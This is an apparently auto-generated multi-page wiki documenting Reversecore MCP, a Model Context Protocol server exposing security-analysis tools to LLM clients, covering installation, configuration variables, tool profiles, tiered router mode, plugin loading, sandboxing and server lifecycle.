# Page: Overview — Reversecore MCP

# Overview — Reversecore MCP

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [PYPI_README.md](PYPI_README.md)
- [README.md](README.md)
- [docs/TOOLS.md](docs/TOOLS.md)
- [docs/benchmarks/profile_footprint.md](docs/benchmarks/profile_footprint.md)
- [mcp-tools.json](mcp-tools.json)
- [reversecore_mcp/__init__.py](reversecore_mcp/__init__.py)
- [reversecore_mcp/core/loader.py](reversecore_mcp/core/loader.py)
- [reversecore_mcp/resources.py](reversecore_mcp/resources.py)
- [reversecore_mcp/server.py](reversecore_mcp/server.py)
- [reversecore_mcp/tools/common/__init__.py](reversecore_mcp/tools/common/__init__.py)
- [scripts/benchmark_profiles.py](scripts/benchmark_profiles.py)
- [scripts/check_api_schema.py](scripts/check_api_schema.py)
- [scripts/fetch_test_binaries.py](scripts/fetch_test_binaries.py)
- [server.json](server.json)
- [tests/e2e/test_mcp_client_e2e.py](tests/e2e/test_mcp_client_e2e.py)
- [tests/unit/ci/test_fetch_test_binaries.py](tests/unit/ci/test_fetch_test_binaries.py)
- [tests/unit/ci/test_tool_catalog.py](tests/unit/ci/test_tool_catalog.py)
- [tests/unit/core/test_protocol_posture.py](tests/unit/core/test_protocol_posture.py)
- [tests/unit/core/test_server_lifespan.py](tests/unit/core/test_server_lifespan.py)
- [tests/unit/tools/common/test_common_plugin.py](tests/unit/tools/common/test_common_plugin.py)
- [tool_manifest.json](tool_manifest.json)

</details>



Reversecore MCP is an enterprise-grade Model Context Protocol (MCP) server designed for AI-assisted security research, malware triage, vulnerability discovery, and digital forensics [README.md:11-13](). By exposing **194 analysis tools** [scripts/check_api_schema.py:31]() through the FastMCP framework [README.md:22](), the server enables LLM clients to execute multi-step binary reverse engineering workflows with byte-level evidentiary provenance [README.md:84-95]().

Sources: [README.md:11-22](), [README.md:84-95](), [scripts/check_api_schema.py:31]()

---

## High-Level Architecture & Core Concepts

The system bridges natural language instructions from AI clients to local or containerized security utilities. It relies on a modular plugin architecture where analysis capabilities are partitioned into distinct domain plugins (such as static analysis, radare2 integration, malware triage, and forensics) [docs/TOOLS.md:26-44]().

```mermaid
graph TD
    subgraph "Natural Language Space"
        NL["Natural Language Investigation Prompt"]
    end

    subgraph "MCP Transport & Server Layer"
        CLI["ClientSession / Stdio / SSE"] --> SVR["server.py (FastMCP)"]
        SVR --> LD[PluginLoader]
    end

    subgraph "Code Entity Space"
        LD --> CP["CommonToolsPlugin (reversecore_mcp/tools/common/)"]
        LD --> RP["Radare2ToolsPlugin (reversecore_mcp/tools/radare2/)"]
        LD --> MP["MalwareToolsPlugin (reversecore_mcp/tools/malware/)"]
        LD --> FP["ForensicsToolsPlugin (reversecore_mcp/tools/forensics/)"]
    end

    NL --> CLI
    CP --> SC["ServiceContainer / ToolResult"]
    RP --> SC
    MP --> SC
    FP --> SC
```
*Figure 1: High-level mapping from natural language investigation prompts through the FastMCP server layer (`reversecore_mcp/server.py`) [tests/unit/core/test_protocol_posture.py:5-40]() and `PluginLoader` [scripts/benchmark_profiles.py:48-56]() into domain-specific plugins [docs/TOOLS.md:26-44]().*

Sources: [docs/TOOLS.md:26-44](), [scripts/benchmark_profiles.py:48-56](), [tests/unit/core/test_protocol_posture.py:5-40]()

---

## Getting Started — Installation, Setup, and Configuration

For installation methods (pip, Docker, uvx), the `reversecore-setup` CLI wizard for auto-configuring AI clients (Cursor, Claude Code, Windsurf, etc.), environment variables (`REVERSECORE_WORKSPACE`, `REVERSECORE_PROFILE`, `MCP_TRANSPORT`, etc.), and `.env.example` references, see [Getting Started — Installation, Setup, and Configuration](#1.1).

Sources: [README.md:38-51](), [docs/benchmarks/profile_footprint.md:58-93]()

---

## Tool Profiles and Tiered Router Mode

For details on the `REVERSECORE_PROFILE` system (`full`, `static`, `malware`, `forensics`, `vuln-research`, `tiered`) [docs/TOOLS.md:10-22](), how `PluginLoader` filters tools per profile [scripts/benchmark_profiles.py:48-59](), the tiered router mode exposing 15 core + 3 router tools, domain expert sub-agents (`call_expert_agent`, `search_tools`, `execute_domain_tool`), and token overhead reduction, see [Tool Profiles and Tiered Router Mode](#1.2).

Sources: [docs/TOOLS.md:10-22](), [docs/benchmarks/profile_footprint.md:1-55](), [scripts/benchmark_profiles.py:48-59]()

---

# Page: Getting Started — Installation, Setup, and Configuration

# Getting Started — Installation, Setup, and Configuration

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.env.example](.env.example)
- [.trivyignore](.trivyignore)
- [docs/getting-started/configuration.md](docs/getting-started/configuration.md)
- [docs/getting-started/installation.md](docs/getting-started/installation.md)
- [docs/getting-started/quickstart.md](docs/getting-started/quickstart.md)
- [docs/getting-started/troubleshooting.md](docs/getting-started/troubleshooting.md)
- [docs/index.md](docs/index.md)
- [docs/user-guide/cross-source-incident-reconstruction.md](docs/user-guide/cross-source-incident-reconstruction.md)
- [pyproject.toml](pyproject.toml)
- [requirements-core.txt](requirements-core.txt)
- [requirements-dev.txt](requirements-dev.txt)
- [requirements-runtime.in](requirements-runtime.in)
- [requirements-runtime.txt](requirements-runtime.txt)
- [requirements.txt](requirements.txt)
- [reversecore_mcp/core/incident_reconstruction.py](reversecore_mcp/core/incident_reconstruction.py)
- [reversecore_mcp/prompts/__init__.py](reversecore_mcp/prompts/__init__.py)
- [reversecore_mcp/prompts/incident_reconstruction.py](reversecore_mcp/prompts/incident_reconstruction.py)
- [reversecore_mcp/setup.py](reversecore_mcp/setup.py)
- [reversecore_mcp/tools/patch_explainer.py](reversecore_mcp/tools/patch_explainer.py)
- [reversecore_mcp/tools/report_tools.py](reversecore_mcp/tools/report_tools.py)
- [scripts/compile-requirements.sh](scripts/compile-requirements.sh)
- [tests/fixtures/incident_reconstruction/multi_source_incident.json](tests/fixtures/incident_reconstruction/multi_source_incident.json)
- [tests/unit/core/test_incident_reconstruction.py](tests/unit/core/test_incident_reconstruction.py)
- [tests/unit/prompts/test_adversarial_prompts.py](tests/unit/prompts/test_adversarial_prompts.py)

</details>



### Purpose and Scope
This page covers the installation, setup, and configuration lifecycle of Reversecore MCP. It details installation methods via `pip`, Docker, and `uvx`, optional dependency extras [pyproject.toml:87-142](), the `reversecore-setup` CLI auto-configuration wizard for AI clients (Cursor, Claude Code, Windsurf, etc.) [pyproject.toml:85](), and environment variable references derived from `.env.example` [.env.example:1-177]().

---

## 1. Installation Methods

Reversecore MCP can be installed via multiple channels depending on the host environment and required isolation guarantees.

### Pip Installation and Optional Extras
The package defines core dependencies and optional feature groups in `pyproject.toml` [pyproject.toml:37-142](). Installing with the `[full]` extra provisions all analysis engines, visualization libraries, and sandboxing runtimes [pyproject.toml:140-142]().

```bash
# Install core package with full analysis features
pip install reversecore-mcp[full]

# Or install specific extras (e.g., analysis and forensics only)
pip install reversecore-mcp[analysis,forensics]
```

### Dependency Management and Compilation
For locked, reproducible installations or container builds, `scripts/compile-requirements.sh` utilizes `uv` to compile universal requirement hashes from `pyproject.toml` [scripts/compile-requirements.sh:1-57]().

```mermaid
graph TD
    A["pyproject.toml"] -->|uv pip compile --all-extras| B["requirements.txt"]
    B -->|Constraints Source| C["requirements-runtime.txt"]
    B -->|Constraints Source| D["requirements-core.txt"]
    
    subgraph CodeEntitySpace
        A
        B
        C
        D
    end

    classDef default fill:#fff,stroke:#000,stroke-width:1px;
```
*Figure 1.1.1: Dependency compilation and locking workflow.*

Sources: `pyproject.toml` [pyproject.toml:1-167](), `scripts/compile-requirements.sh` [scripts/compile-requirements.sh:1-57]()

---

## 2. Setup Wizard and Client Auto-Configuration

The package provides a setup wizard registered via project scripts as `reversecore-setup` [pyproject.toml:85](). This wizard inspects local AI coding assistants and model context protocol clients (such as Cursor, Claude Code, and Windsurf) to inject the correct server configuration paths and command flags.

```mermaid
graph TD
    subgraph NaturalLanguageSpace
        A["User Command: reversecore-setup"] --> B["Detect Installed AI Clients"]
        B --> C["Write MCP JSON Configuration"]
    end

    subgraph CodeEntitySpace
        D["reversecore_mcp.setup:main"] --> E["PluginLoader"]
        E --> F["FastMCP Client Registry"]
    end

    A -.-> D
    C -.-> F

    classDef default fill:#fff,stroke:#000,stroke-width:1px;
```
*Figure 1.1.2: Client auto-configuration mapping natural language setup commands to entrypoint code entities.*

Executing the wizard configures local client configuration files automatically:
```bash
reversecore-setup
```

Sources: `pyproject.toml` [pyproject.toml:83-86]()

---

## 3. Environment Variables and Configuration Reference

The server behavior is parameterized through environment variables (prefixed with `REVERSECORE_` and `MCP_`) as outlined in `.env.example` [.env.example:1-177](). 

### Core Configuration Variables

| Variable Name | Default Value | Description |
| :--- | :--- | :--- |
| `REVERSECORE_WORKSPACE` | Current Directory | Workspace directory for binary analysis artifacts and outputs [.env.example:13]() |
| `MCP_TRANSPORT` | `stdio` | Protocol transport mode: `stdio`, `http`, `sse`, or `streamable-http` [.env.example:16]() |
| `MCP_HOST` | `127.0.0.1` | HTTP bind address when `MCP_TRANSPORT=http` [.env.example:21]() |
| `MCP_PORT` | `8000` | HTTP bind port when `MCP_TRANSPORT=http` [.env.example:22]() |
| `LOG_LEVEL` | `INFO` | Logging severity (`DEBUG`, `INFO`, `WARNING`, `ERROR`, `CRITICAL`) [.env.example:27]() |
| `REVERSECORE_PROFILE` | `full` | Active tool profile limiting exposed tool sets [docs/getting-started/configuration.md]() |
| `REVERSECORE_SANDBOX_ENABLED` | `false` | Enables containerized or restricted process sandboxing for dynamic execution [.env.example:103]() |
| `REVERSECORE_VT_API_KEY` | None | VirusTotal API v3 key required for `vt_lookup` [.env.example:174]() |

Sources: `.env.example` [.env.example:1-177]()

---

## 4. Configuration Initialization Flow

When the server process starts, configuration values are parsed from the environment and validated against security and path constraints.

```mermaid
graph TD
    subgraph ConfigurationParsing
        A["Environment Variables (REVERSECORE_*, MCP_*)"] --> B["pydantic Settings Model"]
        B --> C["Workspace Path Validation"]
        C --> D["ServiceContainer Initialization"]
    end

    classDef default fill:#fff,stroke:#000,stroke-width:1px;
```
*Figure 1.1.3: Configuration initialization and validation data flow.*

Sources: `.env.example` [.env.example:1-177](), `pyproject.toml` [pyproject.toml:37-74]()

---

# Page: Tool Profiles and Tiered Router Mode

# Tool Profiles and Tiered Router Mode

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [docs/TOOLS.md](docs/TOOLS.md)
- [docs/benchmarks/profile_footprint.md](docs/benchmarks/profile_footprint.md)
- [docs/development/progressive_disclosure.md](docs/development/progressive_disclosure.md)
- [docs/user-guide/handoff-bundle.md](docs/user-guide/handoff-bundle.md)
- [mcp-tools.json](mcp-tools.json)
- [reversecore_mcp/core/config.py](reversecore_mcp/core/config.py)
- [reversecore_mcp/core/execution.py](reversecore_mcp/core/execution.py)
- [reversecore_mcp/core/tiered.py](reversecore_mcp/core/tiered.py)
- [reversecore_mcp/tools/common/__init__.py](reversecore_mcp/tools/common/__init__.py)
- [reversecore_mcp/tools/common/meta_tools.py](reversecore_mcp/tools/common/meta_tools.py)
- [scripts/benchmark_profiles.py](scripts/benchmark_profiles.py)
- [scripts/check_api_schema.py](scripts/check_api_schema.py)
- [tests/e2e/test_mcp_client_e2e.py](tests/e2e/test_mcp_client_e2e.py)
- [tests/fixtures/pcap/sample_traffic.pcap](tests/fixtures/pcap/sample_traffic.pcap)
- [tests/unit/ci/test_tool_catalog.py](tests/unit/ci/test_tool_catalog.py)
- [tests/unit/core/test_protocol_posture.py](tests/unit/core/test_protocol_posture.py)
- [tests/unit/core/test_sandbox.py](tests/unit/core/test_sandbox.py)
- [tests/unit/core/test_tool_profiles.py](tests/unit/core/test_tool_profiles.py)
- [tests/unit/tools/common/test_common_plugin.py](tests/unit/tools/common/test_common_plugin.py)
- [tool_manifest.json](tool_manifest.json)

</details>



## Purpose and Scope
This page details the `REVERSECORE_PROFILE` configuration system, the `PluginLoader` mechanism for runtime tool filtering, and the **Tiered Router Mode**. Together, these subsystems optimize Large Language Model (LLM) context window utilization, reduce token consumption by up to 91.9%, decrease cold-start latency, and eliminate tool hallucinations caused by excessive schema exposure during binary reverse engineering, malware analysis, and digital forensics tasks.

---

## 1. The `REVERSECORE_PROFILE` System
Reversecore MCP wraps 194 analysis tools across diverse security domains [docs/TOOLS.md:1-6](). Exposing all schemas simultaneously consumes ~40,000+ tokens of LLM context during session initialization [docs/benchmarks/profile_footprint.md:14-27](). To solve this, the codebase implements modular profiles selectable via the `REVERSECORE_PROFILE` environment variable [docs/benchmarks/profile_footprint.md:3-6]().

The available profiles and their tool counts are:
- `full`: 194 tools (Complete All-in-One Suite) [docs/TOOLS.md:16]().
- `static`: 135 tools (Reverse Engineering & Decompilation) [scripts/benchmark_profiles.py:33]().
- `malware`: 108 tools (Threat Triage & Malware Analysis) [scripts/benchmark_profiles.py:34]().
- `forensics`: 84 tools (Digital & Memory Forensics) [scripts/benchmark_profiles.py:35]().
- `vuln-research`: 141 tools (Vulnerability Hunting & Exploitation) [scripts/benchmark_profiles.py:36]().
- `tiered`: 18 tools (Context-Optimized Router Mode) [scripts/benchmark_profiles.py:37]().

Sources: [docs/TOOLS.md:10-22](), [scripts/benchmark_profiles.py:28-38](), [docs/benchmarks/profile_footprint.md:10-20]()

---

## 2. `PluginLoader` and Pre-Import Isolation
The `PluginLoader` class dynamically discovers and filters tool plugins based on the active profile configuration [scripts/benchmark_profiles.py:48-59](). 

### Architecture and Data Flow
```mermaid
graph TD
    subgraph "Natural Language Space"
        A["LLM Client Session"]
    end
    subgraph "Code Entity Space"
        B["PluginLoader (reversecore_mcp/core/loader.py)"]
        C["REVERSECORE_PROFILE Env Var"]
        D["FastMCP Instance (fastmcp.FastMCP)"]
        E["Plugin Subclasses (reversecore_mcp/tools/*)"]
    end
    A -->|"Initializes session"| C
    C -->|"Selects profile"| B
    B -->|"Discovers & filters plugins"| E
    E -->|"Registers allowed tools"| D
    D -->|"Exposes filtered JSON schema"| A
```
*Figure 1: Plugin discovery and schema filtering data flow.*

By applying profile filters during the discovery phase rather than runtime execution, `PluginLoader` prevents heavy subsystem modules (such as Volatility3 memory forensics or Scapy packet analysis) from importing when running lightweight profiles like `static` [docs/benchmarks/profile_footprint.md:35-42](). This achieves pre-import module isolation, minimizing memory overhead and accelerating cold-start times [docs/benchmarks/profile_footprint.md:35-42]().

Sources: [scripts/benchmark_profiles.py:48-59](), [docs/benchmarks/profile_footprint.md:35-42]()

---

## 3. Tiered Router Mode and Token Overhead Reduction
When `REVERSECORE_PROFILE=tiered` is configured, Reversecore MCP enters **Tiered Router Mode** via `setup_tiered_mode()` [scripts/benchmark_profiles.py:64-67](). Instead of exposing all 194 tool schemas directly, the server restricts the active tool set to **15 core tools + 3 router tools (18 total)** [docs/benchmarks/profile_footprint.md:19-29]().

### Benchmark Footprint Comparison
| Profile | Registered Tools | Schema Size (Bytes) | Schema Size (KB) | Schema Reduction | Est. Context Tokens (~4B/tok) | Tokens Saved |
|:---|:---:|:---:|:---:|:---:|:---:|:---:|
| `full` | 194 | 162,473 B | 158.7 KB | Baseline (0%) | ~40,618 | — |
| `static` | 135 | 105,866 B | 103.4 KB | **-34.8%** | ~26,466 | **+14,152 tok** |
| `malware` | 108 | 106,162 B | 103.7 KB | **-34.7%** | ~26,540 | **+14,078 tok** |
| `forensics` | 84 | 64,197 B | 62.7 KB | **-60.5%** | ~16,049 | **+24,569 tok** |
| `vuln-research` | 141 | 111,620 B | 109.0 KB | **-31.3%** | ~27,905 | **+12,713 tok** |
| `tiered` | 18 | 13,146 B | 12.8 KB | **-91.9%** | ~3,286 | **+37,332 tok** |

Sources: [docs/benchmarks/profile_footprint.md:12-20]()

---

## 4. Domain Expert Sub-Agents & Routing Mechanics
In Tiered Router Mode, the LLM maintains a minimal context overhead (~3,286 tokens) while retaining on-demand access to all capabilities via three dedicated router tools:
1. `call_expert_agent`: Dispatches complex multi-step analysis tasks to specialized domain sub-agents.
2. `search_tools`: Dynamically searches the complete 194-tool catalog for specific analysis needs.
3. `execute_domain_tool`: Executes any unexposed or domain-specific tool on-demand without bloating the primary conversation schema.

```mermaid
graph TD
    subgraph "Natural Language Space"
        NL["LLM Prompt: \"Analyze packet capture and find C2 IP\""]
    end
    subgraph "Code Entity Space"
        T["Tiered Router (reversecore_mcp/core/tiered.py)"]
        R1["call_expert_agent"]
        R2["search_tools"]
        R3["execute_domain_tool"]
        D["Forensics Domain Tools (Vol3/Scapy)"]
    end
    NL -->|"Dispatches goal"| T
    T -->|"Evaluates route"| R1
    R1 -->|"Queries registry"| R2
    R2 -->|"Identifies target"| R3
    R3 -->|"Invokes directly"| D
    D -->|"Returns structured ToolResult"| NL
```
*Figure 2: Tiered router execution flow bridging natural language intent to domain tool execution.*

Sources: [docs/benchmarks/profile_footprint.md:29-49](), [reversecore_mcp/tools/common/__init__.py:63-67]()

---

# Page: Core Architecture

# Core Architecture

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [reversecore_mcp/core/config.py](reversecore_mcp/core/config.py)
- [reversecore_mcp/core/execution.py](reversecore_mcp/core/execution.py)
- [reversecore_mcp/core/loader.py](reversecore_mcp/core/loader.py)
- [reversecore_mcp/resources.py](reversecore_mcp/resources.py)
- [reversecore_mcp/server.py](reversecore_mcp/server.py)
- [tests/unit/core/test_sandbox.py](tests/unit/core/test_sandbox.py)
- [tests/unit/core/test_server_lifespan.py](tests/unit/core/test_server_lifespan.py)
- [tests/unit/core/test_tool_profiles.py](tests/unit/core/test_tool_profiles.py)

</details>



## Purpose and Scope

The core infrastructure layer located in `reversecore_mcp/core/` and its surrounding initialization modules provide the foundational backbone for the Reversecore MCP server. This layer handles cross-cutting concerns including configuration management, subprocess sandboxing, plugin discovery, service dependency injection, telemetry instrumentation, and asynchronous resource lifetimes. 

This page serves as a high-level overview of the core subsystem architecture. For deep technical details, consult the respective child pages linked below.

```mermaid
graph TD
    subgraph "Server Initialization & Entry"
        A["server_lifespan()\nreversecore_mcp/server.py:32-144"] --> B["PluginLoader\nreversecore_mcp/core/loader.py:89-182"]
        A --> C["Settings\nreversecore_mcp/core/config.py:52-204"]
    end

    subgraph "Execution & Security Layer"
        D["SandboxExecutor\nreversecore_mcp/core/execution.py:81-183"] --> E["execute_subprocess_async()\nreversecore_mcp/core/execution.py"]
    end

    subgraph "Instrumentation & Services"
        F["log_execution()\nreversecore_mcp/resources.py:123-154"] --> G["MetricsCollector\nreversecore_mcp/core/metrics.py"]
        H["ServiceContainer\nreversecore_mcp/core/container.py"] --> I["R2ConnectionPool"]
    end

    A --> D
    A --> H
    B --> F

    classDef default fill:#f9f,stroke:#333,stroke-width:2px;
```
*Diagram 1: Core Subsystems Interaction Architecture*

Sources:
- `reversecore_mcp/server.py:32-144` []()
- `reversecore_mcp/core/loader.py:89-182` []()
- `reversecore_mcp/core/config.py:52-204` []()
- `reversecore_mcp/core/execution.py:81-183` []()
- `reversecore_mcp/resources.py:123-154` []()

---

## 2.1. Server Lifecycle, Plugin Loader, and Resource Registry

The server lifecycle is managed through an asynchronous context manager (`server_lifespan`) defined in `reversecore_mcp/server.py:32-144`. It coordinates workspace provisioning, environment dependency validation (such as `radare2` and `graphviz`), database initializations, and embedded task queue startup with guaranteed teardown guarantees in its `finally` block `[tests/unit/core/test_server_lifespan.py:17-101]()`.

Plugin discovery is handled by `PluginLoader` (`[reversecore_mcp/core/loader.py:89-182]()`), which filters tool modules based on active tool profiles (`full`, `static`, `malware`, `forensics`, `vuln-research`) before module import occurs `[tests/unit/core/test_tool_profiles.py:22-136]()`. Resources and virtual file systems are registered using the `reversecore://` URI scheme.

For details, see [Server Lifecycle, Plugin Loader, and Resource Registry](#2.1).

Sources:
- `reversecore_mcp/server.py:32-144` []()
- `reversecore_mcp/core/loader.py:89-182` []()
- `tests/unit/core/test_server_lifespan.py:17-101` []()
- `tests/unit/core/test_tool_profiles.py:22-136` []()

---

## 2.2. Configuration and Settings

Configuration management is implemented via Pydantic v2 `BaseSettings` (`Settings` class in `[reversecore_mcp/core/config.py:52-204]()`). It reads environment variables prefixed with `REVERSECORE_` and `MCP_`, offering strict type conversion, default value fallbacks to temporary directories, and runtime validation for file size limits, timeouts, workspace paths, and transport modes (`[reversecore_mcp/core/config.py:73-204]()`). Thread-safe singleton access patterns are enforced across workers.

For details, see [Configuration and Settings](#2.2).

Sources:
- `reversecore_mcp/core/config.py:52-204` []()

---

## 2.3. Security Framework — Path Validation, Sandbox, and Command Spec

Security enforcement relies on workspace-scoped path validators to prevent path traversal vulnerabilities, alongside command-injection filters. The `SandboxExecutor` helper (`[reversecore_mcp/core/execution.py:81-183]()`) translates execution requests into isolated configurations either via Docker host mode or container-level privilege dropping (`setpriv`), validated against rules in `[tests/unit/core/test_sandbox.py:70-174]()`.

For details, see [Security Framework — Path Validation, Sandbox, and Command Spec](#2.3).

Sources:
- `reversecore_mcp/core/execution.py:81-183` []()
- `tests/unit/core/test_sandbox.py:70-174` []()

---

## 2.4. Subprocess Execution and Sandbox Isolation

Asynchronous subprocess execution is centralized through `execute_subprocess_async`, which streams standard output and error streams in chunks, applies strict output size caps to prevent memory exhaustion, tracks processes via `resource_manager`, and enforces timeout handling.

```mermaid
sequenceDiagram
    participant Caller as "Tool Plugin"
    participant Exec as "execute_subprocess_async()"
    participant Sandbox as "SandboxExecutor.wrap_cmd()"
    participant Subproc as "Async Subprocess"

    Caller->>Exec: "Run tool command"
    Exec->>Sandbox: "wrap_cmd(cmd)"
    Sandbox-->>Exec: "Sandboxed command (Docker/setpriv)"
    Exec->>Subproc: "Create subprocess exec"
    Subproc-->>Exec: "Stream stdout/stderr (8KB chunks)"
    Exec-->>Caller: "Return ToolResult / output string"
```
*Diagram 2: Subprocess Execution and Sandbox Isolation Pipeline*

Sources:
- `reversecore_mcp/core/execution.py` []()

---

## 2.5. Instrumentation — Logging, Metrics, Decorators, and Error Handling

Cross-cutting operational logging, correlation tracking, and metrics collection are integrated via decorators such as `@log_execution` and `@track_metrics` (combined in `resource_decorator` at `[reversecore_mcp/resources.py:123-154]()`). Exceptions are caught and mapped centrally to structured `ToolResult` error formats with retry/backoff policies.

For details, see [Instrumentation — Logging, Metrics, Decorators, and Error Handling](#2.5).

Sources:
- `reversecore_mcp/resources.py:123-154` []()

---

## 2.6. Service Container, R2 Connection Pool, and Caching

Dependency injection and connection management are provided by `ServiceContainer` and `R2ConnectionPool`. Radare2 connections are pooled with LRU eviction and adaptive analysis tiers. Multi-layered caching subsystems (`analysis_cache`, `result_cache`, `binary_cache`, `evidence_cache`) accelerate iterative investigations.

For details, see [Service Container, R2 Connection Pool, and Caching](#2.6).

Sources:
- `reversecore_mcp/core/container.py` []()

---

## 2.7. Result Contracts, Validators, and JSON Utilities

All tool executions conform to unified result contracts (`ToolResult`, `ToolSuccess`, `ToolError`). Input arguments are sanitized using dedicated validators (`[reversecore_mcp/core/validators.py]()`), while high-performance JSON serialization is handled by `orjson` (`[reversecore_mcp/core/json_utils.py]()`) to guarantee optimal throughput under heavy tool loads.

For details, see [Result Contracts, Validators, and JSON Utilities](#2.7).

Sources:
- `reversecore_mcp/core/validators.py` []()
- `reversecore_mcp/core/json_utils.py` []()

---

# Page: Server Lifecycle, Plugin Loader, and Resource Registry

# Server Lifecycle, Plugin Loader, and Resource Registry

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [reversecore_mcp/core/container.py](reversecore_mcp/core/container.py)
- [reversecore_mcp/core/loader.py](reversecore_mcp/core/loader.py)
- [reversecore_mcp/core/metrics.py](reversecore_mcp/core/metrics.py)
- [reversecore_mcp/core/r2_helpers.py](reversecore_mcp/core/r2_helpers.py)
- [reversecore_mcp/core/r2_pool.py](reversecore_mcp/core/r2_pool.py)
- [reversecore_mcp/resources.py](reversecore_mcp/resources.py)
- [reversecore_mcp/server.py](reversecore_mcp/server.py)
- [tests/unit/core/test_container.py](tests/unit/core/test_container.py)
- [tests/unit/core/test_loader.py](tests/unit/core/test_loader.py)
- [tests/unit/core/test_r2_helpers.py](tests/unit/core/test_r2_helpers.py)
- [tests/unit/core/test_r2_pool.py](tests/unit/core/test_r2_pool.py)
- [tests/unit/core/test_server_lifespan.py](tests/unit/core/test_server_lifespan.py)

</details>



## Purpose and Scope
This document details the core initialization, plugin discovery, and resource management subsystems of the Reversecore MCP server. It covers the asynchronous server lifespan orchestration (`server_lifespan`), tool profile filtering and dynamic module loading via `PluginLoader`, and the virtual resource registry supporting the `reversecore://` URI scheme, path traversal protection, and file hashing utilities.

---

## 1. Server Lifecycle and Initialization (`server_lifespan`)

The Reversecore MCP server lifecycle is managed through an asynchronous context manager `server_lifespan` defined in `reversecore_mcp/server.py` [reversecore_mcp/server.py:31-32](). This function orchestrates the complete startup sequence, resource allocation, background worker spawning, and guaranteed cleanup via a robust `try...finally` block [reversecore_mcp/server.py:48-190]().

### Startup Sequence
1. **Workspace Validation**: Ensures the designated root workspace directory exists, creating parent directories as necessary (`settings.workspace.mkdir`) [reversecore_mcp/server.py:49-55]().
2. **Dependency Checks**: Probes the host environment via `shutil.which` for critical binaries (`radare2`, `java`, and Graphviz `dot`), logging warnings if optional capabilities are missing [reversecore_mcp/server.py:57-83]().
3. **Resource Manager Activation**: Starts the background process tracker and resource manager (`resource_manager.start()`) [reversecore_mcp/server.py:86-88]().
4. **AI Memory Store Initialization**: Initializes the persistent SQLite/vector memory store (`initialize_memory_store`) [reversecore_mcp/server.py:90-97]().
5. **Extension Discovery**: Discovers and activates external extension plugins via `get_extension_registry().discover_all()` [reversecore_mcp/server.py:102-117]().
6. **Background Tasks & Task Queue**: Spawns the file cleanup task (`_cleanup_old_files`) and the embedded ARQ task queue worker if Redis is configured [reversecore_mcp/server.py:119-139]().
7. **Execution Yield**: Yields control to the FastMCP serving loop (`yield`) [reversecore_mcp/server.py:143]().

### Graceful Shutdown
Regardless of whether the server exits normally, encounters a startup failure, or raises an exception during execution, the `finally` block guarantees complete resource unwinding [reversecore_mcp/server.py:145-190](). It stops the ARQ worker, closes Redis connections, stops the `resource_manager`, closes the AI memory store, and terminates all active `r2pipe` connection pools [reversecore_mcp/server.py:151-190]().

```mermaid
stateDiagram-v2
    direction TB
    [*] --> Startup: "server_lifespan(server)"
    Startup --> WorkspaceCheck: "settings.workspace.mkdir(parents=True, exist_ok=True)"
    WorkspaceCheck --> DependencyCheck: "shutil.which('radare2'/'java'/'dot')"
    DependencyCheck --> ResourceManagerStart: "await resource_manager.start()"
    ResourceManagerStart --> MemoryStoreInit: "await initialize_memory_store(settings.memory_db_path)"
    MemoryStoreInit --> PluginDiscovery: "get_extension_registry().discover_all()"
    PluginDiscovery --> BackgroundTasks: "create_task(_cleanup_old_files) & ARQ worker"
    BackgroundTasks --> Running: "yield (Server Running)"
    Running --> Shutdown: "Exception or Normal Exit (finally)"
    Shutdown --> WorkerStop: "await worker.close()"
    WorkerStop --> RedisClose: "await close_redis()"
    RedisClose --> ResourceManagerStop: "await resource_manager.stop()"
    ResourceManagerStop --> [*]
```
Sources: `reversecore_mcp/server.py:31-190` [reversecore_mcp/server.py:31-190]()

---

## 2. Dynamic Plugin Discovery and Tool Profiles (`PluginLoader`)

The `PluginLoader` class located in `reversecore_mcp/core/loader.py` is responsible for discovering, filtering, and instantiating modular tool plugins [reversecore_mcp/core/loader.py:89-95](). 

### Tool Profiles
To optimize token overhead and resource consumption, `TOOL_PROFILES` defines capability-based groupings of plugins [reversecore_mcp/core/loader.py:15-68](). Supported profiles include:
* `full` (and aliases `tiered`, `agents`, `core`): Loads all available tool plugins [reversecore_mcp/core/loader.py:16-29,65-67]().
* `static`: Restricts to static analysis, radare2, common, server, and reporting tools [reversecore_mcp/core/loader.py:30-36]().
* `malware`: Focuses on malware analysis, dynamic tracing, deobfuscation, and analysis tools [reversecore_mcp/core/loader.py:37-45]().
* `forensics`: Restricts to memory forensics, disk analysis, and forensics plugins [reversecore_mcp/core/loader.py:46-52]().
* `vuln-research` (alias `vuln_research`): Focuses on vulnerability discovery, source auditing, and CVE hunting [reversecore_mcp/core/loader.py:53-61,64]().

### Pre-Import Filtering and Manifest Mapping
To prevent importing heavy Python dependencies (such as angr, Volatility3, or LIEF) when they are excluded by the active profile, `MODULE_TO_PLUGIN_NAME` maps module prefixes to plugin names [reversecore_mcp/core/loader.py:70-86](). During recursive package traversal via `pkgutil.walk_packages()`, `is_module_allowed()` evaluates whether a module should be imported before executing `importlib.import_module()` [reversecore_mcp/core/loader.py:124-165]().

```mermaid
flowchart TD
    Start["PluginLoader.discover_plugins(package_path)"] --> Walk["pkgutil.walk_packages()"]
    Walk --> CheckMod{"is_module_allowed(name)"}
    CheckMod -- "False (Excluded by Profile)" --> SkipMod["Skip Module Import"]
    CheckMod -- "True" --> ImportMod["importlib.import_module(name)"]
    ImportMod --> InspectClasses["inspect.getmembers() for Plugin subclasses"]
    InspectClasses --> CheckPlugin{"is_plugin_allowed(plugin_name)"}
    CheckPlugin -- "False" --> SkipPlugin["Skip Plugin Registration"]
    CheckPlugin -- "True" --> Instantiate["plugin_instance = item()"]
    Instantiate --> Register["Register in PluginLoader._plugins"]
    Register --> End["Return list[Plugin]"]
```
Sources: `reversecore_mcp/core/loader.py:15-182` [reversecore_mcp/core/loader.py:15-182]()

---

## 3. Resource Registry and Virtual File System (`resources.py`)

The resource subsystem in `reversecore_mcp/resources.py` registers virtual URI endpoints (typically under the `reversecore://` scheme) that expose binary file summaries, structural analysis reports, and dynamic security tags to connected MCP clients.

### Key Architectural Mechanisms
* **File Hash Calculation**: `_calculate_file_hashes()` computes cryptographic digests (MD5, SHA1, SHA256) and fuzzy hashes (SSDEEP) in 64KB streaming chunks [reversecore_mcp/resources.py:92-120]().
